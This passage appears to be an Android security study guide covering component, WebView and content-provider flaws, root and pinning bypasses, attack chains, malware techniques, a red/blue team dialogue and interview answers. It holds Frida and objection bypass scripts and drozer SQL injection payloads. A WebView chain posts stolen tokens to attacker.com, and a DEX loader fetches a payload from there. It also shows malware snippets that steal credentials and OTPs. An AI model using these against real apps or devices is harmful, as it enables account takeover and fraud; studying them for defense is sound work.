sc.init(null, trustAllCerts, new java.security.SecureRandom());
HttpsURLConnection.setDefaultSSLSocketFactory(sc.getSocketFactory());
```

### Exported Components Vulnerabilities

**Activity Hijacking**:

```xml
<!-- VULNERABLE: Admin activity is exported with no protection -->
<activity android:name=".AdminDashboard"
          android:exported="true" />
```

```bash
# Exploit: Launch admin activity directly
adb shell am start -n com.vulnerable.app/.AdminDashboard
# OR via drozer:
run app.activity.start --component com.vulnerable.app \
    com.vulnerable.app.AdminDashboard
```

**Content Provider SQL Injection**:

```java
// VULNERABLE: Content provider with SQL injection
@Override
public Cursor query(Uri uri, String[] projection, String selection,
                    String[] selectionArgs, String sortOrder) {
    SQLiteDatabase db = helper.getReadableDatabase();
    String userId = uri.getLastPathSegment();
    return db.rawQuery(
        "SELECT * FROM users WHERE id = " + userId, null);
    // Attacker can send: content://com.vuln.provider/users/1 OR 1=1
    // This becomes: SELECT * FROM users WHERE id = 1 OR 1=1
    // Returns ALL users!
}
```

```bash
# Exploit with drozer
run app.provider.query \
    content://com.vulnerable.app.provider/users/1%20OR%201=1
```

**Intent Sniffing — Implicit intents broadcast their data to any registered receiver**:

```java
// VULNERABLE: Sending sensitive data via implicit intent
Intent intent = new Intent("com.example.PAYMENT_RESULT");
intent.putExtra("transaction_id", txnId);
intent.putExtra("amount", amount);
sendBroadcast(intent);
// ANY app can register to receive "com.example.PAYMENT_RESULT"

// SECURE: Use explicit intent or add permission check
Intent intent = new Intent(this, PaymentResultReceiver.class);  // Explicit
// OR
sendBroadcast(intent, "com.example.RECEIVE_PAYMENT");  // Permission required
```

### WebView Vulnerabilities

**addJavascriptInterface — Exposing Java to untrusted web content**:

```java
// VULNERABLE: Exposing Java interface to untrusted web content
webView.addJavascriptInterface(new JavaBridge(), "Android");
webView.loadUrl("https://attacker-controlled-site.com");

class JavaBridge {
    @JavascriptInterface
    public String readFile(String path) {
        // READS ANY FILE the app can access!
        return new String(Files.readAllBytes(Paths.get(path)));
    }
    
    @JavascriptInterface
    public void sendToServer(String data) {
        // Exfiltrates data to attacker's server
    }
}

// Attacker's JS:
// var content = Android.readFile("/data/data/com.victim/shared_prefs/creds.xml");
// Android.sendToServer(content);
```

**File access in WebView**:

```java
// VULNERABLE: Allowing file access in WebView
WebSettings settings = webView.getSettings();
settings.setAllowFileAccess(true);
settings.setAllowFileAccessFromFileURLs(true);
settings.setAllowUniversalAccessFromFileURLs(true);

// An XSS in a loaded web page can now:
// 1. Redirect to file:///data/data/com.victim/shared_prefs/creds.xml
// 2. Read the file content
// 3. Exfiltrate it
```

---

## 5. Root Detection & Bypasses

### Understanding Root Detection

"Root" on Android means having superuser (UID 0) access — the highest privilege level on the system. Many apps try to detect whether the device is rooted and refuse to run if it is.

```
ROOT DETECTION CHECKS:

1. FILE EXISTENCE CHECKS
   /system/app/Superuser.apk
   /system/xbin/su
   /system/bin/su
   /sbin/su
   /data/local/tmp/su

2. COMMAND EXECUTION
   Try to run "su" and see if it succeeds
   "which su" - checks if su is in PATH

3. PACKAGE DETECTION
   Is Magisk Manager installed? (package: com.topjohnwu.magisk)
   Is SuperSU installed? (package: eu.chainfire.supersu)

4. SYSTEM PROPERTIES
   ro.build.tags = test-keys (production = release-keys)
   ro.debuggable = 1

5. SELINUX STATUS
   SELinux in permissive mode indicates rooted device

6. BUILD TYPE
   Non-release builds often on rooted/development devices
```

### Bypassing Root Detection

**Method 1: Frida Script**:

```javascript
Java.perform(function() {
    var File = Java.use("java.io.File");
    File.exists.implementation = function() {
        var path = this.getAbsolutePath();
        if (path.indexOf("su") !== -1 || path.indexOf("magisk") !== -1) {
            return false;
        }
        return this.exists();
    };
    
    try {
        var RootBeer = Java.use("com.scottyab.rootbeer.RootBeer");
        RootBeer.isRooted.implementation = function() {
            return false;
        };
    } catch(e) { }
});
```

**Method 2: objection one-liner**:

```bash
android root disable
```

**Method 3: Magisk Hide / Zygisk DenyList**

Magisk has built-in features to hide root from specific apps:
```
Magisk Manager app:
    Settings -> Zygisk -> Enable
    Configure DenyList -> Find banking app -> Enable
```

**Why root detection is weak by itself**:

Root detection is "security through obscurity" — it relies on attackers not knowing how to bypass it. Every serious mobile security researcher knows how to bypass it in minutes. The fundamental problem: the check runs in the same process as the app, on the same processor, using the same OS. If an attacker controls the device (which root implies), they can intercept any check.

### SafetyNet and Play Integrity

Google's SafetyNet API (now replaced by Play Integrity API) provides server-verified attestation:

```java
// App requests attestation
SafetyNetClient client = SafetyNet.getClient(this);
Task<SafetyNetApi.AttestationResponse> task = 
    client.attest(nonce, API_KEY);

// Response is a JWS (JSON Web Signature) sent to YOUR server
// YOUR server verifies it with Google's public key
```

The response includes:
- `ctsProfileMatch`: true if device passes Android compatibility tests
- `basicIntegrity`: true if device has not been tampered with
- `evaluationType`: BASIC or HARDWARE (hardware attestation is much stronger)

**SafetyNet bypass techniques**:
- MagiskHide / Zygisk DenyList can fool basic SafetyNet
- Hardware attestation (evaluationType=HARDWARE) is significantly harder to bypass as it requires actual TEE compromising
- Universal SafetyNet Fix Magisk module patches the attestation process

---

## 6. Certificate Pinning & Bypasses

### What Certificate Pinning Does

When your browser visits https://yourbank.com, it verifies the server's TLS certificate against the operating system's list of trusted Certificate Authorities (CAs). The problem: there are hundreds of trusted CAs. If ANY of them is compromised, a MITM attacker can intercept your "secure" connection.

Certificate pinning solves this by hardcoding which certificates or public keys are acceptable for specific domains.

```
WITHOUT PINNING:
App <-> MITM Proxy (using cert from CompromisedCA) <-> Real Server
App: "Is this cert from a trusted CA?" YES (CompromisedCA is trusted)
App: Connection proceeds through MITM proxy

WITH PINNING:
App <-> MITM Proxy (using cert from CompromisedCA) <-> Real Server
App: "Is this cert's fingerprint in my pinned list?" NO
App: CONNECTION REFUSED
```

### Implementation Methods

**OkHttp Certificate Pinner**:

```java
OkHttpClient client = new OkHttpClient.Builder()
    .certificatePinner(new CertificatePinner.Builder()
        .add("api.example.com", 
             "sha256/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=")
        .add("api.example.com",
             "sha256/BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=")  // Backup pin
        .build())
    .build();
```

**Network Security Config** (declarative XML):

```xml
<network-security-config>
    <domain-config>
        <domain includeSubdomains="true">api.example.com</domain>
        <pin-set expiration="2025-01-01">
            <pin digest="SHA-256">AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=</pin>
            <pin digest="SHA-256">BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=</pin>
        </pin-set>
    </domain-config>
</network-security-config>
```

### MITM Setup with Burp Suite

```
MITM TRAFFIC INTERCEPTION SETUP:

1. Start Burp Suite on attacker machine
   Proxy -> Options -> Add listener on 8080

2. Configure Android emulator proxy
   Settings -> WiFi -> Long press network -> Modify network
   Proxy: Manual, Proxy hostname: 10.0.2.2, Port: 8080
   (10.0.2.2 is the host machine from Android emulator)

3. Install Burp CA certificate
   Browse to http://burpsuite in emulator -> Download CA cert
   Settings -> Security -> Install certificate

   For Android 7+, user-installed CAs are NOT trusted for apps
   by default. Need to add to Network Security Config:
   <base-config>
       <trust-anchors>
           <certificates src="system"/>
           <certificates src="user"/>
       </trust-anchors>
   </base-config>

4. For Android 7+ without modifying the app:
   - Root the device
   - Move Burp cert to /system/etc/security/cacerts/
   - Now it is a system CA
```

### Bypassing Certificate Pinning

objection makes it trivial:

```bash
# Single command to bypass all common pinning implementations
android sslpinning disable
```

**Manual patch via Smali**:

```bash
# 1. Decompile app
apktool d app.apk -o app_decompiled

# 2. Find pinning code in smali
grep -r "CertificatePinner\|checkServerTrusted\|verify" app_decompiled/smali/

# 3. Find the checkServerTrusted method in custom TrustManager
# Patch it to do nothing (empty implementation):
# Remove all instructions, just add: return-void

# 4. Recompile and sign
apktool b app_decompiled -o app_patched.apk
java -jar uber-apk-signer.jar --apks app_patched.apk
```

### Why Certificate Pinning Fails and What Actually Works

Certificate pinning is a client-side control. It is implemented in the same app process that an attacker can instrument with Frida. The fundamental problem is the same as root detection: the check runs on hardware the attacker controls.

**What actually provides stronger guarantees**:

**Mutual TLS (mTLS)**: Both client and server authenticate each other with certificates. The server has the client's certificate public key. Even if an attacker intercepts traffic, they cannot forge client certificates. Combined with hardware-backed keystore (certificate private key never leaves the TEE), this is extremely strong.

**Server-side anomaly detection**: If you know your app should only connect from certain IP ranges, or connection patterns change indicating proxy, alarm bells should ring.

The honest answer: certificate pinning is a tool for raising the cost of MITM attacks, not eliminating them. For truly sensitive apps, server-side validation of device integrity (Play Integrity API with hardware attestation) is more reliable than any client-side pinning implementation.

---

## 7. Android Exploitation — Real Attack Chains

### Attack Chain 1: Content Provider Data Extraction with Drozer

```
ATTACK CHAIN:

1. Identify target app's content providers
2. Find unprotected provider
3. Extract sensitive data
4. Leverage SQL injection for more

Step 1: Find attack surface
drozer> run app.package.attacksurface com.vulnerable.bank
Attack Surface:
  2 activities exported
  1 broadcast receivers exported  
  1 content providers exported

Step 2: Get content provider details
drozer> run app.provider.info -a com.vulnerable.bank
Package: com.vulnerable.bank
  Authority: com.vulnerable.bank.provider
  Read Permission: null    <-- NO READ PERMISSION REQUIRED
  Write Permission: null

Step 3: Query the provider
drozer> run app.provider.query content://com.vulnerable.bank.provider/accounts
| id | account_number      | balance  | user_id |
|----|---------------------|----------|---------|
| 1  | 1234-5678-9012-3456 | 50000.00 | 42      |

Step 4: Try SQL injection
drozer> run app.provider.query \
    content://com.vulnerable.bank.provider/accounts \
    --projection "* FROM accounts UNION SELECT account_number,pin,balance,user_id FROM pins--"
```

### Attack Chain 2: WebView XSS to File Read

```
ATTACK CHAIN:

App loads user-controlled URL in WebView:
    webView.loadUrl(getIntent().getStringExtra("url"));
    webView.getSettings().setAllowFileAccess(true);
    webView.addJavascriptInterface(new Bridge(), "App");

Attacker-controlled webpage contains:
    <script>
    var xhr = new XMLHttpRequest();
    xhr.open('GET', 'file:///data/data/com.victim.app/shared_prefs/auth.xml');
    xhr.onload = function() {
        App.sendData(xhr.responseText);
    };
    xhr.send();
    </script>

Java bridge:
    @JavascriptInterface
    public void sendData(String data) {
        new Thread(() -> {
            URL url = new URL("https://attacker.com/collect");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.getOutputStream().write(data.getBytes());
        }).start();
    }

RESULT: Attacker reads auth tokens, passwords from app's private storage
```

### Attack Chain 3: Intent Injection — OAuth Token Theft

```
VICTIM APP OAUTH FLOW:

1. App starts OAuth flow:
   Intent intent = new Intent(Intent.ACTION_VIEW, 
       Uri.parse("https://accounts.google.com/oauth/authorize?..." +
                 "&redirect_uri=myapp://oauth/callback"));
   startActivity(intent);

2. User logs in on browser, Google redirects to:
   myapp://oauth/callback?code=4/P7q7W91...

ATTACK:
Malicious app registers same deep link handler:
    <activity android:name=".MaliciousCallback">
        <intent-filter>
            <action android:name="android.intent.action.VIEW"/>
            <data android:scheme="myapp" android:host="oauth"/>
        </intent-filter>
    </activity>

If Android routes to malicious app, it receives:
    getIntent().getData() -> "myapp://oauth/callback?code=4/P7q7W91..."

Malicious app exchanges the auth code for tokens:
    POST https://oauth2.googleapis.com/token
    code=4/P7q7W91...
    
Attacker now has OAuth tokens for victim's account.

DEFENSE: Use HTTPS redirect URIs with verified App Links (Digital Asset Links)
```

### Attack Chain 4: Tapjacking (Overlay Attack)

```
TAPJACKING ATTACK:

+----------------------------------+
| Legitimate App UI                |
|                                  |
|   [GRANT DEVICE ADMIN]   <---- Hidden transparent button underneath
|                                  |
+----------------------------------+
|   MALICIOUS OVERLAY              | <-- On top, looks like something else
|   "Tap here for free prizes!"    |
|                                  |
+----------------------------------+

User thinks they are clicking "Get Prize"
Actually clicking "Grant Device Admin" underneath

ANDROID DEFENSE:
- filterTouchesWhenObscured attribute on views
- Android 12 restricted which apps can create overlays

CODE TO DEFEND against tapjacking:
button.setFilterTouchesWhenObscured(true);
// Touches are ignored if another window overlays this view
```

### Attack Chain 5: StrandHogg Task Hijacking (CVE-2019-9978, CVE-2020-0096)

```
STRANDHOGG TASK HIJACKING:

Normal flow:
User opens Banking App -> Sees Banking App login

StrandHogg attack:
1. Malicious app is installed
2. Malicious app registers a phishing activity with:
   taskAffinity="com.bank.app"    (same as banking app)
   allowTaskReparenting="true"
   
3. When banking app opens, malicious app's activity
   slides into banking app's task

4. User sees FAKE banking login screen
5. User enters credentials -> sent to attacker

STRANDHOGG 2.0 (CVE-2020-0096):
- Used reflection to set task affinity dynamically
- Much harder to detect
- Exploited via malicious startActivity() call

DEFENSE:
Android 10+ has mitigations for StrandHogg 2.0
```

### Attack Chain 6: Zip Path Traversal in APK Installers (CVE-2014-6324 style)

```
ZIP PATH TRAVERSAL ATTACK:

When Android installs an APK (which is a ZIP file),
the package installer extracts files to the app directory.

Malicious APK contains entry:
    ../../../../system/bin/malicious_binary

If path traversal is not sanitized:
    Entry extracted to: /system/bin/malicious_binary
    Replaces a system binary with malicious code

CVE-2014-6324 (Fake ID): 
    Related class - allowed fake identity in APK signing chain
    to impersonate Google Wallet plugin

DEFENSE: Path sanitization in Package Installer
    Android patched this, but custom update mechanisms
    in OEM software can still have variants of this bug
```

---

## 8. Android Malware Techniques

### Overlay Attacks — Banking Trojans

Banking trojans are the most financially damaging Android malware. Their primary technique is overlay attacks: displaying fake UI on top of banking apps to steal credentials.

```
OVERLAY ATTACK FLOW:

1. User installs "useful" app (fake game, utility)
2. App requests SYSTEM_ALERT_WINDOW permission
   (Shows as "Display over other apps" - users often allow this)

3. App monitors which app is in foreground:
   ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
   String topApp = am.getRunningTasks(1).get(0).topActivity.getPackageName();

4. When banking app comes to foreground:
   if (topApp.equals("com.wellsfargo.mobile")) {
       showOverlay(R.layout.fake_wells_fargo_login);
   }

5. User sees pixel-perfect fake login screen
6. Credentials sent to C&C server
7. Overlay dismissed, real banking app appears

NOTABLE BANKING TROJANS USING THIS:
- Anubis (also stole Google Authenticator codes)
- Cerberus (had remote access features too)
- SharkBot (also performed automatic money transfers)
- Flubot (spread via SMS phishing, impersonated delivery apps)
```

### Accessibility Service Abuse

Android's Accessibility Service was designed to help users with disabilities. Malware has weaponized this massively.

```java
// Malware requests Accessibility Service permission
// Once granted, malware AccessibilityService can:

@Override
public void onAccessibilityEvent(AccessibilityEvent event) {
    AccessibilityNodeInfo root = getRootInActiveWindow();
    
    // Find specific fields
    List<AccessibilityNodeInfo> passwordFields = 
        root.findAccessibilityNodeInfosByViewId("com.bank.app:id/password_field");
    
    if (!passwordFields.isEmpty()) {
        String password = passwordFields.get(0).getText().toString();
        // Send to C&C
    }
    
    // Perform clicks automatically (for automatic fraud - ATS: Automated Transfer System)
    AccessibilityNodeInfo confirmButton = 
        root.findAccessibilityNodeInfosByText("Confirm Transfer").get(0);
    confirmButton.performAction(AccessibilityNodeInfo.ACTION_CLICK);
}
```

**Why it is extremely hard to defend against**: The accessibility service is operating at the same privilege level as any other app. From your banking app's perspective, a human is clicking through it normally. The actions look identical to legitimate user interaction.

### Device Administrator Abuse

Android's Device Administration API allows apps to enforce device policies. Malware uses this for persistence:

```java
DevicePolicyManager dpm = 
    (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);

// Once granted Device Admin, app can wipe device if user tries to remove malware:
@Override
public void onDisableRequested(Context context, Intent intent) {
    // Trigger factory reset when user tries to revoke admin
    // dpm.wipeData(0) -> FACTORY RESET
}

// Lock screen with custom password (ransomware)
dpm.resetPassword("malware_password", 0);
// User is locked out of their own phone
```

### SMS Interception for OTP Theft

```java
// SmsReceiver registered for SMS_RECEIVED broadcast:
@Override
public void onReceive(Context context, Intent intent) {
    Bundle bundle = intent.getExtras();
    SmsMessage[] messages = (SmsMessage[]) bundle.get("pdus");
    for (SmsMessage message : messages) {
        String body = message.getMessageBody();
        if (body.contains("verification code") || 
            body.contains("OTP") ||
            body.matches(".*\\d{6}.*")) {
            exfiltrateOTP(body);
        }
    }
}

// Even without READ_SMS permission:
// Accessibility Service can read SMS content as it appears on screen
```

### Dynamic DEX Loading

Advanced Android malware avoids detection by not including malicious code in the initial APK:

```java
// Download malicious DEX at runtime
URL url = new URL("https://attacker.com/payload.dex");
File dexFile = new File(getDir("dex", 0), "payload.dex");
// ... download to dexFile ...

// Load and execute the downloaded DEX
DexClassLoader loader = new DexClassLoader(
    dexFile.getAbsolutePath(),
    getDir("dex", 0).getAbsolutePath(),
    null,
    getClassLoader()
);

Class<?> payloadClass = loader.loadClass("com.attacker.Payload");
Object payload = payloadClass.newInstance();
payloadClass.getMethod("execute").invoke(payload);

// Benefits for attacker:
// - APK on Play Store appears clean (no malicious code)
// - Payload can be changed server-side without updating app
// - Hard for static analysis tools to catch
```

### Rooting Malware — Triada and xHelper

**Triada** (discovered 2016, still active variants):
- Found pre-installed in the system partition of cheap Android phones from certain Chinese manufacturers (supply chain attack)
- Injects itself into Zygote (the parent process of all Android apps)
- Because it runs inside every app, it can modify app behavior from within
- Used to redirect in-app purchases to attacker's accounts
- Cannot be removed without flashing clean firmware

**xHelper** (2019-2020):
- Achieved persistence by reinstalling itself after removal
- Infected /system partition if device was rootable
- The dropper was often found in unofficial app stores disguised as phone cleaner apps
- Created hidden files in /system/xbin/ that reinstalled the malware even after factory reset

```
TRIADA INFECTION CHAIN:

Phone manufactured with Triada pre-installed
    -> Phone sold to consumer
    -> Consumer installs banking app
    -> Triada is already running inside every process (via Zygote injection)
    -> When in-app purchase happens:
       -> Triada intercepts the Google Play billing intent
       -> Replaces legitimate payment receiver with Triada receiver
       -> Payment goes to attacker's account
       -> User sees normal "purchase successful" message

No user interaction required
No permissions needed
No way to remove without flashing clean firmware
```

### How Google Play Protect Detects Malware

```
PLAY PROTECT DETECTION LAYERS:

1. PRE-UPLOAD SCANNING (Play Store submission)
   Static analysis of APK before it goes live
   Signature comparison against known malware families
   Behavioral simulation in sandbox environment

2. ON-DEVICE SCANNING
   Play Protect app scans installed apps regularly
   Uses ML model running on-device
   Checks against cloud-based malware signatures
   
3. BEHAVIORAL ANALYSIS (Cloud)
   ML models detect anomalous patterns:
   - Unusual network connections
   - Excessive permission usage
   - Pattern matches known malware behavior

4. VERIFY APPS
   Before installing sideloaded APK:
   Hash compared against known malicious APKs

LIMITATIONS:
   - Zero-day malware with no signatures = not detected
   - Behavioral bypasses: malware can detect Play Protect scanning
     and behave normally during scan, malicious after
   - Encrypted C&C communications are opaque
```

---

## Expert Discussion: Alex & Jordan

*Alex is a senior red team operator specializing in mobile security. Jordan is a blue team defender working for a financial institution's mobile security team. They are debating real-world edge cases, threat models, and the effectiveness of controls.*

---

**Jordan**: Alex, I keep getting asked to add root detection to our banking app. My gut says it is mostly security theater, but management wants it. What is your actual experience with it?

**Alex**: Honestly, Jordan, you are right that it is not a strong control by itself. I have bypassed root detection in literally every banking app I have ever tested. It takes maybe 5 minutes with objection. But the key question is: who are you defending against?

**Jordan**: Fair point. We are not worried about nation-states. We are worried about malware on customer devices and fraudsters who might be testing our app.

**Alex**: In that case, root detection has real value as a signal. Combine it with Play Integrity API attestation and you significantly raise the bar against malware. Most commodity banking trojans do not bother defeating SafetyNet — they just run on non-rooted devices and abuse Accessibility Services instead.

**Jordan**: That is actually what I see most of in threat intelligence. The Accessibility Service abuse is far more common than root-based attacks on our customers. Should we be doing something specific about that?

**Alex**: The honest answer is you cannot block it from the app side. If a user granted an app Accessibility permission, it can read your app's screen. The best you can do is detect it — check if any suspicious accessibility services are running when your app is active.

**Jordan**: But then what? Refuse to run? That seems like it would cause false positives.

**Alex**: Exactly. Bank of America tried a draconian approach and got tons of customer complaints because their app blocked people who had legitimate accessibility apps running. The right answer is risk-based transaction monitoring on the server side. If someone transfers $10,000 right after an unusual accessibility service showed up, flag that for review.

**Jordan**: Let us talk about Pegasus. I read that NSO Group was exploiting Android devices without any user interaction. How does that even work on modern Android with all these defenses?

**Alex**: Pegasus used a chain of zero-day vulnerabilities. The Android version used a Chrome vulnerability to get initial code execution in the browser's renderer process, then a kernel vulnerability to escape the sandbox and gain root, then a TEE attack to persist even through factory resets. Each step exploited a different layer of Android's defenses.

**Jordan**: So Verified Boot did not protect against it?

**Alex**: Pegasus had a persistence mechanism that survived even factory resets on some devices. They found ways to write to hardware-backed storage that gets preserved across resets. This is extremely sophisticated — most malware cannot do this. But it shows that with enough resources and zero-days, every layer can be defeated.

**Jordan**: That is depressing. What DOES work against nation-state actors?

**Alex**: For most organizations' threat models, Pegasus-level actors are not the concern. For the rest: hardware security keys (FIDO2 with physical keys) are much harder to phish than any software authentication. Keep the OS updated — those Pegasus zero-days get patched once discovered. Use a dedicated "clean" device for the most sensitive operations.

**Jordan**: Speaking of updates, I want to ask about supply chain attacks via malicious SDKs. We use third-party analytics SDKs in our app. How worried should I be?

**Alex**: Very worried. This is the attack vector that keeps me up at night more than almost anything else. MobonoGram, Durak, and dozens of other apps in the Play Store were found to contain malicious SDKs that were added without the app developer's knowledge. The SDK vendor was the attacker.

**Jordan**: How do you even detect that? The developer thought they were adding a legitimate analytics SDK.

**Alex**: It is really hard to detect. The malicious code is in a dependency, often several levels deep. The SDK might behave normally for weeks or months, then phone home for a payload. Supply chain attacks against npm, PyPI, and Maven Central are increasingly common.

**Jordan**: What would you recommend we do?

**Alex**: Pin your dependencies. Instead of implementation 'com.analytics:sdk:+' (latest version, automatically downloaded), specify exact versions and verify their SHA256 hashes. Review the permissions each SDK uses — they inherit your app's permissions. Conduct due diligence on SDK vendors, especially smaller ones.

**Jordan**: What about just not using third-party SDKs?

**Alex**: Ideally yes, but in practice that is not realistic. Facebook Login, Google Analytics, Firebase — these are everywhere. The Facebook SDK alone is in something like 25% of Android apps in the Play Store. If Facebook's SDK were compromised, it would be the largest software supply chain attack in history.

**Jordan**: Let us talk about Google Play Protect's effectiveness. We have customers who ask whether they need a third-party antivirus app on Android.

**Alex**: For most users, Play Protect is sufficient and third-party AV has questionable value. Play Protect has Google's vast database of malware signatures and can scan even sideloaded apps. Third-party AV apps on Android often have more permissions than they need, and some are actually malware themselves.

**Jordan**: I have seen reports about antivirus apps leaking data to China.

**Alex**: Yes, this has been documented. Several "security" apps from smaller vendors were found to upload device information to servers in China. If users want extra protection, I would recommend they simply not install apps from outside the Play Store and keep their OS updated, rather than installing AV software.

**Jordan**: What is the biggest misconception you see about Android security?

**Alex**: That Android is less secure than iOS. Both platforms have strong security models. Android is actually more customizable and allows researchers more access (ADB, bootloader unlocking, sideloading), which makes it look more exploitable. But for a properly managed Android device — updated OS, apps only from Play Store, no sideloading — the security is comparable to iOS.

**Jordan**: What about fragmentation? That is always cited as an Android weakness.

**Alex**: Fragmentation was a much bigger problem 5-7 years ago. Now Google has Google Play System Updates (Project Mainline) which allows security patches to be delivered without a full OS update, directly through the Play Store. Critical components like media codecs, DNS resolver, and network stack can be updated this way.

**Jordan**: Still, a phone from an OEM that stopped supporting it 2 years ago but the hardware is fine...

**Alex**: That is the real gap. Low-end Android phones from budget brands get maybe 2 years of updates. Then they are running an unpatched OS. Google's response is Android Enterprise Recommended program, which requires 3 years of security updates, but that does not help users who already bought cheap phones.

**Jordan**: From a mobile security testing perspective, what is the most underrated technique you use?

**Alex**: Traffic analysis on the device. Most testers focus on Frida and static analysis. But watching exactly what network requests an app makes, in what order, with what data, reveals an enormous amount about the backend architecture. I have found entire internal API surfaces by watching what an app calls. Sometimes the app is fine but the API it talks to has no authentication.

**Jordan**: Interesting. And from a defensive perspective, what do you wish more mobile developers understood?

**Alex**: That the device is not a trusted environment. Everything that happens on-device can be tampered with. Root detection, certificate pinning, local encryption — these are all client-side controls that a sufficiently motivated attacker can bypass. The real security has to be on the server: proper authentication, authorization that cannot be bypassed by replaying modified requests, rate limiting, anomaly detection, and transaction monitoring.

**Jordan**: The "zero trust for mobile" mindset.

**Alex**: Exactly. Your app should assume it is running on a compromised device and design accordingly. Minimize what the client can do without server validation. Sign requests with hardware-backed keys so they cannot be replayed. And monitor for anomalies — an account doing 50 transactions in 10 seconds is probably not a human.

---

## Top 10 Android Security Interview Questions

### Q1: Explain the Android application sandbox. How does it work and what are its limitations?

**Answer**: The Android application sandbox is built on top of Linux's discretionary access control system. When an app is installed, Android assigns it a unique Linux user ID (UID). The app's process runs under this UID, and all files the app creates are owned by this UID. Because Linux enforces file permissions at the kernel level, no other app running under a different UID can read those files.

This sandboxing is enforced at multiple levels:
- **File system**: Each app's data directory (/data/data/package.name/) has permissions set so only that UID can access it
- **Memory**: The CPU's MMU enforces process memory isolation; processes cannot read each other's RAM
- **IPC**: Apps communicate only through documented, permission-checked channels (Binder, Intents)

**Limitations**:
- **Kernel vulnerabilities**: A bug in the Linux kernel can bypass all sandbox controls. Kernel exploits are the most powerful Android attack primitives.
- **Shared resources**: Some system resources are shared (clipboard, certain sysfs entries) and can leak information between apps
- **Explicitly shared data**: Apps can share data via content providers, file providers, or explicit file sharing. If these are misconfigured, data leaks occur.
- **Root bypass**: With root access, all Unix file permissions can be bypassed by switching UID to 0 (root) or the target app's UID
- **Side-channel attacks**: Apps can infer information about other apps via timing, cache usage, or power consumption without directly reading their data
- **SELinux gaps**: Complex policy sets can have gaps that allow unintended access

The sandbox is best understood as defense-in-depth, not an absolute barrier. It raises the cost of attacks significantly while not being impenetrable.

---

### Q2: What is Binder IPC and why is it critical to Android security?

**Answer**: Binder is Android's custom inter-process communication (IPC) mechanism, implemented as a Linux kernel driver. It is the primary way Android apps communicate with system services and with each other.

**Why Android needed Binder**: Standard Linux IPC mechanisms lack proper authentication or are too slow for the frequent service calls Android needs. Binder provides authenticated, efficient RPC that the kernel mediates.

**How it works securely**:
1. Processes open /dev/binder and register services
2. When Process A calls Process B via Binder, the kernel driver intercepts the transaction
3. The driver automatically attaches the caller's UID and PID to the transaction — this cannot be spoofed by userspace code
4. Process B can call Binder.getCallingUid() and Binder.getCallingPid() to learn who called it
5. System services use this to enforce permissions

**Security implications**:
- Binder is how the permission system works in practice
- Vulnerabilities in the Binder driver (kernel space) are extremely serious. CVE-2019-2215 ("Bad Binder") was a use-after-free in the Binder driver that led to kernel privilege escalation
- System services that improperly check caller identity allow privilege escalation without kernel exploits
- Binder transactions can carry file descriptors (via ParcelFileDescriptor), allowing controlled file sharing between apps

---

### Q3: Describe the DEX bytecode execution pipeline and how ART differs from Dalvik.

**Answer**: Android apps are written in Java or Kotlin, which compiles to JVM bytecode (.class files). These are then compiled to DEX (Dalvik Executable) format by the D8/R8 compiler. DEX is designed for mobile: it has a single shared constant pool per file, compact register-based instruction format, and is more memory-efficient than JVM bytecode.

**Dalvik** (Android 1.0 to 4.3):
- Interpreted DEX at runtime using a just-in-time (JIT) compiler
- Low install-time cost, but slower runtime execution

**ART (Android Runtime)** (Android 5.0+):
- Original ART: Ahead-of-Time (AOT) compilation at install time using dex2oat
- Entire DEX file compiled to native OAT format stored in /data/dalvik-cache/
- Faster execution, larger storage footprint, slower installs

**Modern ART (Android 7+)**: Hybrid approach
1. App installed quickly (no full AOT compilation)
2. JIT compiler builds profile of hot methods during first few runs
3. During device charging/idle, dex2oat does profile-guided AOT compilation of hot paths
4. Best of both: fast installs plus fast runtime for commonly used code

**Security relevance**:
- DEX format is high-level enough that decompilers (JADX) can recover near-original Java source code, making reverse engineering easier than native code
- Understanding the pipeline is important for understanding where malware can hook in: DEX loading, ART compilation, and native execution all have different characteristics

---

### Q4: How does certificate pinning work and what are the best practices for implementation?

**Answer**: Certificate pinning is a technique where an app hardcodes which TLS certificates or public keys are acceptable for specific domains, instead of trusting any certificate signed by the OS's trusted CAs.

**Why it is needed**: The OS trust store contains hundreds of CAs. Any compromised CA can issue a valid certificate for any domain. Pinning ensures only your specific certificate or its public key hash is accepted.

**Implementation methods**:
1. **OkHttp CertificatePinner**: Add sha256/ hash of the certificate's SubjectPublicKeyInfo to OkHttpClient configuration
2. **Network Security Config**: Declarative XML configuration, easy to audit
3. **Custom TrustManager**: Most flexible but most error-prone

**Best practices**:
- **Pin to public key, not certificate**: Certificates expire; the underlying RSA/EC public key may persist. Pin the public key hash.
- **Multiple pins**: Always include at least one backup pin (different key). If you only pin one key and lose the private key, you have locked users out.
- **Expiry dates**: Set expiration dates so pins do not outlive the keys.
- **Server-controlled override**: Have a mechanism to push new pins before rotating certificates.
- **Mutual TLS for highest security**: Have the server also verify the client's certificate. With hardware-backed keystore, the client certificate's private key never leaves the TEE.

**Why pinning alone is not sufficient**: Pinning is a client-side control. On a rooted device or with Frida, it can be bypassed in minutes. Server-side validation (Play Integrity API, anomaly detection, proper auth) is more reliable.

---

### Q5: Explain how Frida works under the hood and why it can bypass security controls that seem impossible to bypass.

**Answer**: Frida is a dynamic instrumentation framework that injects a JavaScript engine (V8) into a running process. Understanding why it is so powerful requires understanding what it can do at the OS level.

**Architecture**:
- A frida-server process runs on the Android device as root
- When you attach to an app, frida-server uses the ptrace() system call to pause the target process
- It injects frida-gadget.so (a shared library containing the V8 JavaScript engine) into the target process
- This library becomes part of the target process's address space
- Your JavaScript runs in the same process as the app, with the same permissions, same memory

**Why it can bypass everything**:
Because Frida runs inside the target process, it has access to everything that process can access:

1. **Function hooking**: Frida can replace function pointers at runtime. When isRooted() is called, Frida's hook intercepts the call before the original code executes.

2. **Memory access**: Frida can read and write any memory the process can access. Private variables, stack frames, heap allocations — all visible.

3. **Class inspection**: Frida can enumerate all loaded Java classes, their methods, and fields.

4. **JNI bridging**: Frida can call native (C) functions and Java methods from its JavaScript context.

